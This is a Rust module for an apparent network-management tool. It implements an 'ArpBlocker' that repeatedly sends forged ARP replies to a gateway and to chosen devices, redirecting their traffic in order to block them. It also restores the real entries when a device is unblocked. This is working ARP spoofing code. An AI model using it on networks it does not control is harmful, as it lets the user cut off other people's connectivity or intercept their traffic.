use crate::model::NetworkInterface;
use anyhow::{bail, Result};
use pnet::datalink::{self, Channel, Config as DatalinkConfig};
use pnet::packet::arp::{ArpHardwareTypes, ArpOperations, MutableArpPacket};
use pnet::packet::ethernet::{EtherTypes, MutableEthernetPacket};
use pnet::packet::{MutablePacket, Packet};
use pnet::util::MacAddr;
use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::JoinHandle;
use std::time::Duration;
use tracing::{info, warn};

const ARP_REPLY_INTERVAL: Duration = Duration::from_secs(2);

type TargetList = Vec<(IpAddr, MacAddr)>;

/// Combined block state (single mutex for atomicity)
struct BlockState {
    blocked: std::collections::HashSet<IpAddr>,
    target_macs: HashMap<IpAddr, MacAddr>,
}

/// ARP-based network blocker using ARP reply spoofing.
///
/// Works by sending forged ARP replies:
/// - To gateway: "I am <victim_ip>" → gateway sends victim's traffic to us
/// - To victim: "I am <gateway_ip>" → victim sends traffic to us
///
/// Must be repeated periodically to maintain the block.
pub struct ArpBlocker {
    interface: NetworkInterface,
    our_mac: MacAddr,
    gateway_ip: IpAddr,
    gateway_mac: MacAddr,
    state: Arc<Mutex<BlockState>>,
    running: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl ArpBlocker {
    /// Create a new ARP blocker. Resolves the gateway MAC address.
    pub fn new(interface: NetworkInterface) -> Result<Self> {
        let gateway_ip = interface
            .gateway
            .ok_or_else(|| anyhow::anyhow!("No gateway configured on interface"))?;

        let our_mac = interface
            .mac
            .as_ref()
            .and_then(|s| parse_mac(s))
            .ok_or_else(|| anyhow::anyhow!("No MAC address on interface"))?;

        // Resolve gateway MAC
        let gateway_mac = resolve_gateway_mac(&interface, gateway_ip)?;

        info!(
            "ArpBlocker initialized: our_mac={}, gateway={}[{}]",
            our_mac, gateway_ip, gateway_mac
        );

        Ok(Self {
            interface,
            our_mac,
            gateway_ip,
            gateway_mac,
            state: Arc::new(Mutex::new(BlockState {
                blocked: std::collections::HashSet::new(),
                target_macs: HashMap::new(),
            })),
            running: Arc::new(AtomicBool::new(false)),
            handle: None,
        })
    }

    /// Start the background ARP reply thread.
    pub fn start(&mut self) {
        if self.running.load(Ordering::SeqCst) {
            return;
        }
        self.running.store(true, Ordering::SeqCst);

        let iface = self.interface.clone();
        let our_mac = self.our_mac;
        let gateway_ip = self.gateway_ip;
        let gateway_mac = self.gateway_mac;
        let state = self.state.clone();
        let running = self.running.clone();

        let handle = std::thread::spawn(move || {
            if let Err(e) = block_loop(
                iface,
                our_mac,
                gateway_ip,
                gateway_mac,
                state,
                running.clone(),
            ) {
                warn!("ArpBlocker thread exited with error: {}", e);
                running.store(false, Ordering::SeqCst);
            }
        });

        self.handle = Some(handle);
        info!("ArpBlocker background thread started");
    }

    /// Stop the background thread.
    pub fn stop(&mut self) {
        self.running.store(false, Ordering::SeqCst);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
        info!("ArpBlocker stopped");
    }

    /// Add a device to the block list.
    pub fn block(&self, ip: IpAddr, mac: MacAddr) {
        let mut s = self.state.lock().unwrap_or_else(|e| e.into_inner());
        s.blocked.insert(ip);
        s.target_macs.insert(ip, mac);
        info!("ArpBlocker: blocked {}", ip);
    }

    /// Remove a device from the block list and send restoration ARP replies.
    pub fn unblock(&self, ip: &IpAddr) {
        let mut s = self.state.lock().unwrap_or_else(|e| e.into_inner());
        s.blocked.remove(ip);
        s.target_macs.remove(ip);
        info!("ArpBlocker: unblocked {}", ip);
        // Note: restoration ARP replies are sent in the block_loop when an IP
        // disappears from the blocked set. We set a flag here to trigger it.
        drop(s);
    }

    /// Check if a device is currently blocked.
    pub fn is_blocked(&self, ip: &IpAddr) -> bool {
        self.state
            .lock()
            .map(|s| s.blocked.contains(ip))
            .unwrap_or(false)
    }

    /// Get list of currently blocked IPs.
    pub fn blocked_ips(&self) -> Vec<IpAddr> {
        self.state
            .lock()
            .map(|s| s.blocked.iter().copied().collect())
            .unwrap_or_default()
    }

    /// Get the gateway IP.
    pub fn gateway_ip(&self) -> IpAddr {
        self.gateway_ip
    }

    /// Get our MAC address.
    pub fn our_mac(&self) -> MacAddr {
        self.our_mac
    }
}

impl Drop for ArpBlocker {
    fn drop(&mut self) {
        self.stop();
    }
}

/// Background loop that sends ARP replies for all blocked targets.
/// Also sends restoration ARP replies for recently-unblocked targets.
fn block_loop(
    interface: NetworkInterface,
    our_mac: MacAddr,
    gateway_ip: IpAddr,
    gateway_mac: MacAddr,
    state: Arc<Mutex<BlockState>>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    // Open raw Ethernet channel
    let pnet_iface = find_pnet_interface(&interface)?;
    let config = DatalinkConfig {
        write_buffer_size: 4096,
        read_buffer_size: 4096,
        ..Default::default()
    };
    let (mut tx, _rx) = match datalink::channel(&pnet_iface, config) {
        Ok(Channel::Ethernet(tx, rx)) => (tx, rx),
        Ok(_) => bail!("Unsupported channel type"),
        Err(e) => bail!("Failed to open Ethernet channel: {e}"),
    };

    // Track previously-blocked targets (IP + MAC) to restore ARP entries on unblock
    let mut prev_targets: HashMap<IpAddr, MacAddr> = HashMap::new();

    while running.load(Ordering::SeqCst) {
        let (targets, unblocked): (TargetList, TargetList) = {
            let s = state.lock().unwrap_or_else(|e| e.into_inner());
            let targets: Vec<(IpAddr, MacAddr)> = s
                .blocked
                .iter()
                .filter_map(|ip| s.target_macs.get(ip).map(|mac| (*ip, *mac)))
                .collect();

            // Detect targets that were blocked last cycle but not this cycle
            let unblocked: Vec<(IpAddr, MacAddr)> = prev_targets
                .iter()
                .filter(|(ip, _)| !s.target_macs.contains_key(*ip))
                .map(|(ip, mac)| (*ip, *mac))
                .collect();

            (targets, unblocked)
        };

        // Send blocking ARP replies for all blocked targets
        for (victim_ip, victim_mac) in &targets {
            // Send to gateway: "I am <victim_ip>" with our MAC
            send_arp_reply(&mut *tx, our_mac, *victim_ip, gateway_mac, gateway_ip);

            // Send to victim: "I am <gateway_ip>" with our MAC
            send_arp_reply(&mut *tx, our_mac, gateway_ip, *victim_mac, *victim_ip);
        }

        // Send restoration ARP replies for unblocked devices: re-teach both
        // the gateway and the victim their real MAC addresses.
        for (victim_ip, victim_mac) in &unblocked {
            // Tell gateway: victim_ip is at victim_mac
            send_arp_reply(&mut *tx, *victim_mac, *victim_ip, gateway_mac, gateway_ip);
            // Tell victim: gateway_ip is at gateway_mac
            send_arp_reply(&mut *tx, gateway_mac, gateway_ip, *victim_mac, *victim_ip);
            info!("ArpBlocker: sent restoration ARP for {}", victim_ip);
        }

        // Update previous blocked target map
        {
            let s = state.lock().unwrap_or_else(|e| e.into_inner());
            prev_targets = s
                .blocked
                .iter()
                .filter_map(|ip| s.target_macs.get(ip).map(|mac| (*ip, *mac)))
                .collect();
        }

        std::thread::sleep(ARP_REPLY_INTERVAL);
    }

    Ok(())
}

/// Send a single ARP reply packet.
fn send_arp_reply(
    tx: &mut dyn pnet::datalink::DataLinkSender,
    sender_mac: MacAddr,
    sender_ip: IpAddr,
    target_mac: MacAddr,
    target_ip: IpAddr,
) {
    let (sender_v4, target_v4) = match (sender_ip, target_ip) {
        (IpAddr::V4(s), IpAddr::V4(t)) => (s, t),
        _ => return,
    };

    let mut buf = vec![0u8; 42]; // 14 Ethernet + 28 ARP
    let mut eth = MutableEthernetPacket::new(&mut buf).unwrap();

    eth.set_destination(target_mac);
    eth.set_source(sender_mac);
    eth.set_ethertype(EtherTypes::Arp);

    let mut arp = MutableArpPacket::new(eth.payload_mut()).unwrap();
    arp.set_hardware_type(ArpHardwareTypes::Ethernet);
    arp.set_protocol_type(EtherTypes::Ipv4);
    arp.set_hw_addr_len(6);
    arp.set_proto_addr_len(4);
    arp.set_operation(ArpOperations::Reply);
    arp.set_sender_hw_addr(sender_mac);
    arp.set_sender_proto_addr(sender_v4);
    arp.set_target_hw_addr(target_mac);
    arp.set_target_proto_addr(target_v4);

    let _ = tx.send_to(eth.packet(), None);
}

/// Resolve the gateway's MAC address.
/// Strategy 1: Parse /proc/net/arp (Linux)
/// Strategy 2: Send ARP request and collect reply
fn resolve_gateway_mac(iface: &NetworkInterface, gateway_ip: IpAddr) -> Result<MacAddr> {
    // Try /proc/net/arp first
    if let Some(mac) = try_arp_cache(gateway_ip) {
        return Ok(mac);
    }

    // Send ARP request
    arp_request_resolve(iface, gateway_ip)
}

/// Try to find a MAC in the system ARP cache (/proc/net/arp on Linux)
fn try_arp_cache(target_ip: IpAddr) -> Option<MacAddr> {
    let content = std::fs::read_to_string("/proc/net/arp").ok()?;
    let target_str = target_ip.to_string();
    for line in content.lines().skip(1) {
        let fields: Vec<&str> = line.split_whitespace().collect();
        if fields.len() >= 4 && fields[0] == target_str && fields[2] != "0x0" {
            return parse_mac(fields[3]);
        }
    }
    None
}

/// Resolve a MAC by sending an ARP request and waiting for a reply.
fn arp_request_resolve(iface: &NetworkInterface, target_ip: IpAddr) -> Result<MacAddr> {
    let pnet_iface = find_pnet_interface(iface)?;
    let config = DatalinkConfig {
        write_buffer_size: 4096,
        read_buffer_size: 4096,
        ..Default::default()
    };
    let (mut tx, mut rx) = match datalink::channel(&pnet_iface, config) {
        Ok(Channel::Ethernet(tx, rx)) => (tx, rx),
        Ok(_) => bail!("Unsupported channel type"),
        Err(e) => bail!("Failed to open Ethernet channel: {e}"),
    };

    let our_mac = iface
        .mac
        .as_ref()
        .and_then(|s| parse_mac(s))
        .unwrap_or(MacAddr::zero());

    let our_ip = match iface.ip {
        IpAddr::V4(ip) => ip,
        _ => bail!("Only IPv4 is supported"),
    };

    let target_v4 = match target_ip {
        IpAddr::V4(ip) => ip,
        _ => bail!("Only IPv4 is supported"),
    };

    // Build ARP request
    let mut buf = vec![0u8; 42];
    let mut eth = MutableEthernetPacket::new(&mut buf).unwrap();
    eth.set_destination(MacAddr::broadcast());
    eth.set_source(our_mac);
    eth.set_ethertype(EtherTypes::Arp);

    let mut arp = MutableArpPacket::new(eth.payload_mut()).unwrap();
    arp.set_hardware_type(ArpHardwareTypes::Ethernet);
    arp.set_protocol_type(EtherTypes::Ipv4);
    arp.set_hw_addr_len(6);
    arp.set_proto_addr_len(4);
    arp.set_operation(ArpOperations::Request);
    arp.set_sender_hw_addr(our_mac);
    arp.set_sender_proto_addr(our_ip);
    arp.set_target_hw_addr(MacAddr::zero());
    arp.set_target_proto_addr(target_v4);

    // Send request
    let _ = tx.send_to(eth.packet(), None);

    // Wait for reply
    let deadline = std::time::Instant::now() + Duration::from_secs(3);
    while std::time::Instant::now() < deadline {
        match rx.next() {
            Ok(frame) => {
                if let Some(eth) = pnet::packet::ethernet::EthernetPacket::new(frame) {
                    if eth.get_ethertype() == EtherTypes::Arp {
                        if let Some(arp) = pnet::packet::arp::ArpPacket::new(eth.payload()) {
                            if arp.get_operation() == ArpOperations::Reply
                                && arp.get_sender_proto_addr() == target_v4
                            {
                                return Ok(arp.get_sender_hw_addr());
                            }
                        }
                    }
                }
            }
            Err(_) => std::thread::sleep(Duration::from_millis(10)),
        }
    }

    bail!("ARP request timeout: could not resolve MAC for {target_ip}")
}

/// Find the pnet interface matching our NetworkInterface
fn find_pnet_interface(iface: &NetworkInterface) -> Result<pnet::datalink::NetworkInterface> {
    datalink::interfaces()
        .into_iter()
        .find(|p| p.name == iface.name)
        .ok_or_else(|| anyhow::anyhow!("pnet interface not found: {}", iface.name))
}

/// Parse "XX:XX:XX:XX:XX:XX" to MacAddr
pub fn parse_mac(s: &str) -> Option<MacAddr> {
    let normalized = s.trim().replace('-', ":");
    let parts: Vec<u8> = normalized
        .split(':')
        .map(|p| {
            if p.len() != 2 {
                return None;
            }
            u8::from_str_radix(p, 16).ok()
        })
        .collect::<Option<Vec<_>>>()?;
    if parts.len() == 6 {
        Some(MacAddr::new(
            parts[0], parts[1], parts[2], parts[3], parts[4], parts[5],
        ))
    } else {
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_mac() {
        let mac = parse_mac("AA:BB:CC:DD:EE:FF").unwrap();
        assert_eq!(mac, MacAddr::new(0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF));
        assert!(parse_mac("invalid").is_none());
        assert!(parse_mac("AA:BB:CC").is_none());
    }
}
